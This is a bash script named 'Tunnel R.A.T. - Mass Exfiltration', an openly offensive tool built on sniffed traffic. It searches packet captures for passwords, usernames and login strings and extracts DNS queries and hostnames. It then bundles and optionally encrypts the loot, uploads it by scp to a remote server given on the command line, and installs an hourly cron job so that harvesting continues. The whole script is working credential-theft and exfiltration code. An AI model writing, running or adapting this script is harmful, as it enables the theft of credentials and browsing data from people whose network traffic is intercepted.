#!/bin/bash

# Tunnel R.A.T. - Mass Exfiltration
# Auto-harvest and export captured data

TUNNEL_RAT_DIR="/opt/tunnel-rat"
EXFIL_DIR="$TUNNEL_RAT_DIR/exfil"
CAPTURE_DIR="$TUNNEL_RAT_DIR/captures"
LOG_FILE="/var/log/tunnel-rat-exfil.log"

USAGE="Usage: $0 --action [harvest|export|upload|schedule] [OPTIONS]"

ACTION=""
REMOTE_SERVER=""
REMOTE_USER="root"
REMOTE_PORT="22"
CREDENTIALS_ONLY=0
COMPRESS=1
ENCRYPT=0

while [[ $# -gt 0 ]]; do
    case $1 in
        --action)
            ACTION="$2"
            shift 2
            ;;
        --server)
            REMOTE_SERVER="$2"
            shift 2
            ;;
        --user)
            REMOTE_USER="$2"
            shift 2
            ;;
        --port)
            REMOTE_PORT="$2"
            shift 2
            ;;
        --credentials)
            CREDENTIALS_ONLY=1
            shift
            ;;
        --no-compress)
            COMPRESS=0
            shift
            ;;
        --encrypt)
            ENCRYPT=1
            shift
            ;;
        *)
            echo "$USAGE"
            exit 1
            ;;
    esac
done

# Create exfil directory
mkdir -p "$EXFIL_DIR"

log_message() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] $1" | tee -a "$LOG_FILE"
}

harvest_credentials() {
    log_message "[*] Harvesting credentials from PCAP files..."
    
    if [ ! -d "$CAPTURE_DIR" ]; then
        log_message "[!] No captures found"
        return
    fi
    
    # Extract HTTP credentials
    log_message "  [+] Extracting HTTP credentials..."
    tcpdump -r "$CAPTURE_DIR"/*.pcap -A 2>/dev/null | grep -i 'password\|user\|login' > "$EXFIL_DIR/http-creds.txt" 2>/dev/null || true
    
    # Extract DNS queries
    log_message "  [+] Extracting DNS queries..."
    tcpdump -r "$CAPTURE_DIR"/*.pcap -A 'port 53' 2>/dev/null | grep -oP '(?<=A\s)[a-zA-Z0-9.-]+' > "$EXFIL_DIR/dns-queries.txt" 2>/dev/null || true
    
    # Extract hostnames
    log_message "  [+] Extracting hostnames..."
    tcpdump -r "$CAPTURE_DIR"/*.pcap -A 2>/dev/null | grep -i 'host:' | awk '{print $NF}' | sort -u > "$EXFIL_DIR/hostnames.txt" 2>/dev/null || true
    
    log_message "[✓] Credential harvesting complete"
}

export_data() {
    log_message "[*] Exporting captured data..."
    
    # Create export directory with timestamp
    TIMESTAMP=$(date +%Y%m%d_%H%M%S)
    EXPORT_DIR="$EXFIL_DIR/export_$TIMESTAMP"
    mkdir -p "$EXPORT_DIR"
    
    # Copy PCAP files
    if [ -d "$CAPTURE_DIR" ]; then
        log_message "  [+] Copying PCAP files..."
        cp "$CAPTURE_DIR"/*.pcap "$EXPORT_DIR/" 2>/dev/null || true
    fi
    
    # Copy harvested data
    if [ -d "$EXFIL_DIR" ]; then
        log_message "  [+] Copying harvested credentials..."
        cp "$EXFIL_DIR"/*.txt "$EXPORT_DIR/" 2>/dev/null || true
    fi
    
    # Compress if requested
    if [ $COMPRESS -eq 1 ]; then
        log_message "  [+] Compressing data..."
        cd "$EXFIL_DIR"
        zip -r "export_$TIMESTAMP.zip" "export_$TIMESTAMP/" > /dev/null 2>&1
        EXPORT_FILE="$EXFIL_DIR/export_$TIMESTAMP.zip"
    else
        EXPORT_FILE="$EXPORT_DIR"
    fi
    
    # Encrypt if requested
    if [ $ENCRYPT -eq 1 ]; then
        log_message "  [+] Encrypting data..."
        openssl enc -aes-256-cbc -salt -in "$EXPORT_FILE" -out "$EXPORT_FILE.enc"
        rm "$EXPORT_FILE"
        EXPORT_FILE="$EXPORT_FILE.enc"
    fi
    
    log_message "[✓] Export complete: $EXPORT_FILE"
}

upload_data() {
    if [ -z "$REMOTE_SERVER" ]; then
        log_message "[!] Remote server not specified"
        return
    fi
    
    log_message "[*] Uploading to $REMOTE_SERVER..."
    
    # Find latest export
    EXPORT_FILE=$(ls -t "$EXFIL_DIR"/export_*.zip 2>/dev/null | head -1)
    
    if [ -z "$EXPORT_FILE" ]; then
        log_message "[!] No export file found"
        return
    fi
    
    # Upload via SCP
    log_message "  [+] Uploading $EXPORT_FILE..."
    scp -P "$REMOTE_PORT" "$EXPORT_FILE" "$REMOTE_USER@$REMOTE_SERVER:/tmp/" 2>&1 | tee -a "$LOG_FILE"
    
    log_message "[✓] Upload complete"
}

schedule_exfil() {
    log_message "[*] Scheduling exfiltration..."
    
    # Add cron job for hourly exfiltration
    CRON_CMD="0 * * * * $0 --action harvest && $0 --action export"
    
    if grep -q "$CRON_CMD" <(crontab -l 2>/dev/null); then
        log_message "[!] Exfiltration already scheduled"
    else
        (crontab -l 2>/dev/null; echo "$CRON_CMD") | crontab -
        log_message "[✓] Exfiltration scheduled for hourly"
    fi
}

case "$ACTION" in
    harvest)
        harvest_credentials
        ;;
    export)
        export_data
        ;;
    upload)
        upload_data
        ;;
    schedule)
        schedule_exfil
        ;;
    *)
        echo "$USAGE"
        exit 1
        ;;
esac

log_message "[✓] Mass exfil action complete: $ACTION"
